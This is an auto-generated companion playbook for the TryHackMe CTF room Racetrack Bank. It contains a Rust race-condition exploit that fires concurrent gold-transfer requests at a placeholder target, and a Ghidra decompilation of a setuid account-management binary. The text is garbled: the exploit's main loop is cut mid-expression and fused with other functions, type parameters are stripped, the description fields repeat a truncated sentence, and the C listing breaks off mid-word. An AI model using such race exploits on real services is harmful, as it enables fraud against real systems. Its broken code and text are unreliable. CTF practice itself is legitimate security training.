# Racetrack Bank

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-B1D88A98D0DF5341`
> Repository: ChrisPritchard/ctf-writeups
> Original path: tryhackme-rooms/racetrackbank.md
> Source: https://github.com/ChrisPritchard/ctf-writeups/blob/44f7d6b618d32e84c253de469c92d5eaefad8602/tryhackme-rooms/racetrackbank.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `general`
**Platform:** TryHackMe
**Difficulty:** 

## Description

This requires the following cargo.toml dependencies: Ensure the appropriate users are created, and update the constant url in the code before running:

## Concept

This requires the following cargo.toml dependencies: Ensure the appropriate users are created, and update the constant url in the code before running:

## Objective

Reproduce the documented solution for Racetrack Bank and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Rust race condition exploiter.
- manageaccounts code

## Tools

strings, file, ghidra

## Phases

### exploitation: Rust race condition exploiter.

This requires the following cargo.toml dependencies: Ensure the appropriate users are created, and update the constant url in the code before running:

```rust
use std::collections::HashMap;
use anyhow::Result;

use futures::{stream, StreamExt};
use reqwest::{Proxy, header::COOKIE, redirect::Policy, Client};

const CONCURRENT: usize = 20;
const SITE_URL: &str = "http://{target_ip}";

async fn client() -> Result {
    Ok(reqwest::Client::builder()
        .redirect(Policy::none())
        .build()?)
}

fn page_url(page: &str) -> String {
    format!("{}/{}", SITE_URL, page)
}

#[tokio::main]
async fn main() -> Result {

    let user1 = get_auth_cookie("test").await?;
    let user2 = get_auth_cookie("test2").await?;

    let mut gold1 = get_gold_amount(&user1).await?;
    while gold1  Result {
    let client = client().await?;
    let mut params = HashMap::new();
    params.insert("username", username);
    params.insert("password", username);
    let resp = client.post(page_url("api/login")).form(&params).send().await?;

    let cookie = &resp.headers()["set-cookie"];
    let cookie = cookie.to_str().unwrap().to_string();
    Ok(cookie[..cookie.find(";").unwrap()+1].to_string())
}

async fn get_gold_amount(cookie: &str) -> Result {
    let client = client().await?;
    let resp = client.get(page_url("home.html")).header(COOKIE, cookie).send().await?;

    let body = resp.text().await?;
    let pos = body.find("Gold: ").unwrap();
    let pos2 = body[pos+6..].find("").unwrap();
    let text = &body[pos+6..pos+pos2].trim();
    Ok(text.parse::().unwrap())
}

async fn race_send(cookie: &str, target_user: &str, amount: i32) -> Result {
    let tasks = vec![(&cookie, &target_user, amount); CONCURRENT];
    let futures = 
        tasks.iter().map(|(cookie, target_user, amount)| async move {
            let client = reqwest::Client::builder()
            .redirect(Policy::none())
            .build().unwrap();

            let mut params = HashMap::new();
            params.insert("user", (**target_user).to_string());
            params.insert("amount", format!("{}", amount));
            client.post(page_url("api/givegold")).header(COOKIE, **cookie).form(&params).send().await.expect("failed to call");
        });
        
    stream::iter(futures).buffer_unordered(CONCURRENT).collect::().await;
    Ok(())
}
```

**Expected:** [dependencies]
anyhow = "1.0.70"
futures = "0.3.27"
reqwest = "0.11.15"
tokio = { version = "1.26.0", features = ["macros", "rt-multi-thread"] }

### analysis: manageaccounts code

this is the main function, which was all that really mattered. i used ghidra 10.2.3 to decompile it, and then renamed variables as necessary as i examined the code.

```c
setresuid(0,0,0);
  if (param_1 < 3) {
    if (param_1 == 1) {
      log_file_path = "log.txt";
    }
    else {
      log_file_path = *(char **)(param_2 + 8);
    }
    log_file_handle = fopen(log_file_path,"w");
    puts("Welcome to the bank API system user Brian!\n");
    showhelp();
    puVar3 = (undefined8 *)&account_opened;
    for (lVar2 = 0x10; lVar2 != 0; lVar2 = lVar2 + -1) {
      *puVar3 = 0;
      puVar3 = puVar3 + (ulong)bVar4 * -2 + 1;
    }
    *(undefined4 *)puVar3 = 0;
    *(undefined2 *)((long)puVar3 + 4) = 0;
    entered_command = getChoice();
    while (entered_command != 'q') {
      valid_action = isValidAction((int)entered_command);
      if (valid_action == '\0') {
        puts("Unrecognised action. Type h for help.\n");
      }
      else {
        fputc((int)entered_command,log_file_handle);
        if (entered_command == 'h') {
          showhelp();
        }
        else if (entered_command == 'f') {
          puts("\nEnter the path to the account file you want to open:");
          max_input = 0x20;
          input = (char *)malloc(0x20);
          getline(&input,&max_input,stdin);
          local_1b8 = strchr(input,10);
          if (local_1b8 != (char *)0x0) {
            *local_1b8 = '\0';
          }
          input_len = strlen(input);
          if (0x1e < input_len) {
            puts("Filename too long...");
            result_code = 1;
            goto LAB_001014f8;
          }
          escape(input);
          fprintf(log_file_handle," \'%s\' ",input);
          iVar1 = EndsWith(input,".account");
          if (iVar1 == 0) {
            puts("That file does not end in .account!");
          }
          else {
            account_file_handle = fopen(input,"r");
            if (account_file_handle == (FILE *)0x0) {
              puts("That account does not exist!");
            }
            else {
              fgets(account_user_type,0xff,account_file_handle);
              is_admin = account_user_type[0] == 'a';
              fgets(account_note,0x32,account_file_handle);
              fgets(account_money,0x32,account_file_handle);
              fclose(account_file_handle);
              strcpy(account_file_name,input);
              account_opened = '\x01';
              puts("File read successful!\n");
            }
          }
        }
        else if (entered_command == 'o') {
          if (account_opened == '\0') {
            puts("You have no account file open!");
          }
          else {
            if (is_admin == '\0') {
              puts("This user is a normal user.");
            }
            else {
              puts("This user is an admin.");
            }
            printf("The user\'s note is: %s\n",account_note);
          }
        }
        else if (entered_command == 'c') {
          if (account_opened == '\0') {
            puts("You have no account file open!");
          }
          else {
            is_admin = is_admin == '\0';
            if ((bool)is_admin) {
              puts("The account type is now admin.");
            }
            else {
              puts("The account type is now normal user.");
            }
          }
        }
        else if (entered_command == 'n') {
          puts("\nEnter the new note for the file:");
          max_input = 0x32;
          input = (char *)malloc(0x32);
          getline(&input,&max_input,stdin);
          local_1c0 = strchr(input,10);
          if (local_1c0 != (char *)0x0) {
            *local_1c0 = '\0';
          }
          input_len = strlen(input);
          if (0x30 < input_len) {
            puts("Note too long...");
            result_code = 1;
            goto LAB_001014f8;
          }
          escape(input);
          fprintf(log_file_handle," \'%s\' ",input);
          if (account_opened == '\0') {
            puts("Error: you need to load a file first!");
          }
          else {
            strcpy(account_note,input);
            puts("Note set successfully!");
          }
        }
        else if (entered_command == 'w') {
          if (account_opened == '\0') {
            puts("You need to load a file first!");
          }
          else {
            account_file_handle2 = fopen(account_file_name,"w");
            if (is_admin == '\0') {
              account_user_type_to_set = &char_a;
            }
            else {
              account_user_type_to_set = &char_v;
            }
            fprintf(account_file_handle2,"%s\n",account_user_type_to_set);
            fprintf(account_file_handle2,"%s\n",account_note);
            fprintf(account_file_handle2,"%s\n",account_money);
            fclose(account_file_handle2);
            puts("Changes written.\n");
          }
        }
        else if (entered_command == 'm') {
          if (account_opened == '\0') {
            puts("You need to load a file first!");
          }
          else {
            printf("This account currently has $%s\n",account_money);
          }
        }
        else if (entered_comm
```

## Source

- Repository: `ChrisPritchard/ctf-writeups`
- Path: `tryhackme-rooms/racetrackbank.md`
- Commit: `44f7d6b618d32e84c253de469c92d5eaefad8602`
- URL: https://github.com/ChrisPritchard/ctf-writeups/blob/44f7d6b618d32e84c253de469c92d5eaefad8602/tryhackme-rooms/racetrackbank.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
